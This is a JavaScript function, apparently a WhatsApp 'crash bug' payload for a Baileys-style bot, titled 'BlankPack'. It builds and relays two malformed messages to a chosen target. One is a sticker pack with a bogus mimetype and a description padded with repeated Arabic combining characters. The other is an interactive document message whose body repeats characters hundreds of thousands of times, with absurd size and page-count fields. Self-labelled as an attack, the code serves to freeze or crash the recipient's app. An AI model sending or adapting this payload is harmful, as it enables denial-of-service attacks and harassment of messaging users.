async function BlankPack(sock, target) {
  const stickerPack = {
    stickerPackMessage: {
      stickers: Array.from({ length: 10 }, (_, i) => ({
        fileName: `sticker_${i}_${Date.now()}.webp`,
        isAnimated: false,
        emojis: ["😮‍💨"],
        accessibilityLabel: "billy",
        isLottie: true,
        mimetype: "application/pdf"
      })),
      fileLength: "9999999999999",
      fileSha256: "4HrZL3oZ4aeQlBwN9oNxiJprYepIKT7NBpYvnsKdD2s=",
      fileEncSha256: "1ZRiTM82lG+D768YT6gG3bsQCiSoGM8BQo7sHXuXT2k=",
      mediaKey: "X9cUIsOIjj3QivYhEpq4t4Rdhd8EfD5wGoy9TNkk6Nk=",
      directPath: "/v/t62.15575-24/24265020_2042257569614740_7973261755064980747_n.enc?ccb=11-4&oh=01_Q5AaIJUsG86dh1hY3MGntd-PHKhgMr7mFT5j4rOVAAMPyaMk&oe=67EF584B&_nc_sid=5e03e0",
      contextInfo: {
        quotedMessage: {
          paymentInviteMessage: {
            serviceType: 3,
            expiryTimestamp: Date.now() + 1814400000
          },
          forwardedAiBotMessageInfo: {
            botName: "META AI",
            botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net",
            creatorName: "Bot"
          }
        }
      },
      packDescription: "ʜᴇᴋsᴇɴ ʜᴇʀᴇ" + "؂ن؃؄ٽ؂ن؃".repeat(10000),// ᴠɪʀᴛᴇx
      mediaKeyTimestamp: "1741150286",
      trayIconFileName: "2496ad84-4561-43ca-949e-f644f9ff8bb9.png",
      thumbnailDirectPath: "/v/t62.15575-24/11915026_616501337873956_5353655441955413735_n.enc?ccb=11-4&oh=01_Q5AaIB8lN_sPnKuR7dMPKVEiNRiozSYF7mqzdumTOdLGgBzK&oe=67EF38ED&_nc_sid=5e03e0",
      thumbnailSha256: "R6igHHOD7+oEoXfNXT+5i79ugSRoyiGMI/h8zxH/vcU=",
      thumbnailEncSha256: "xEzAq/JvY6S6q02QECdxOAzTkYmcmIBdHTnJbp3hsF8=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "ODBkYWY0NjE1NmVlMTY5ODNjMTdlOGE3NTlkNWFkYTRkNTVmNWY0ZThjMTQwNmIyYmI1ZDUyZGYwNGFjZWU4ZQ==",
      stickerPackSize: "999999999",
      stickerPackOrigin: "1"
    }
  };

  const m1 = generateWAMessageFromContent(target, stickerPack, {
    isSecret: true
  });

  await sock.relayMessage(target, m1.message, {
    messageId: m1.key.id,
//    noSelfSync: true
  });

  const VxzMsg = {
    groupMentionedMessage: {
      message: {
        interactiveMessage: {
          header: {
            documentMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0&mms3=true",
              mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
              fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
              fileLength: "9999999999999999",
              pageCount: 0x9184e729fff,
              mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
              fileName: "×ʜᴇᴋsᴇɴ ᴀᴛᴛᴀᴄᴋ ʏᴏᴜ一緒.",
              fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
              directPath: "/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1715880173",
              contactVcard: true
            },
            title: "ʜᴇᴋsᴇɴ ᴀᴛᴛᴀᴄᴋ ʏᴏᴜ一緒",
            hasMediaAttachment: true
          },
          body: {
            text: "ꦽ".repeat(500000) + "_*~@8~*_\n".repeat(500000) + "@8".repeat(500000)
          },
          nativeFlowMessage: {},
          contextInfo: {
            mentionedJid: Array.from({ length: 5 }, () => "1@newsletter"),
            groupMentions: [
              {
                groupJid: "0@s.whatsapp.net",
                groupSubject: "anjay"
              }
            ]
          }
        }
      }
    }
  };

  const m2 = generateWAMessageFromContent(target, VxzMsg, {});
  await sock.relayMessage(target, m2.message, {
    messageId: m2.key.id,
//    noSelfSync: true
  });
}
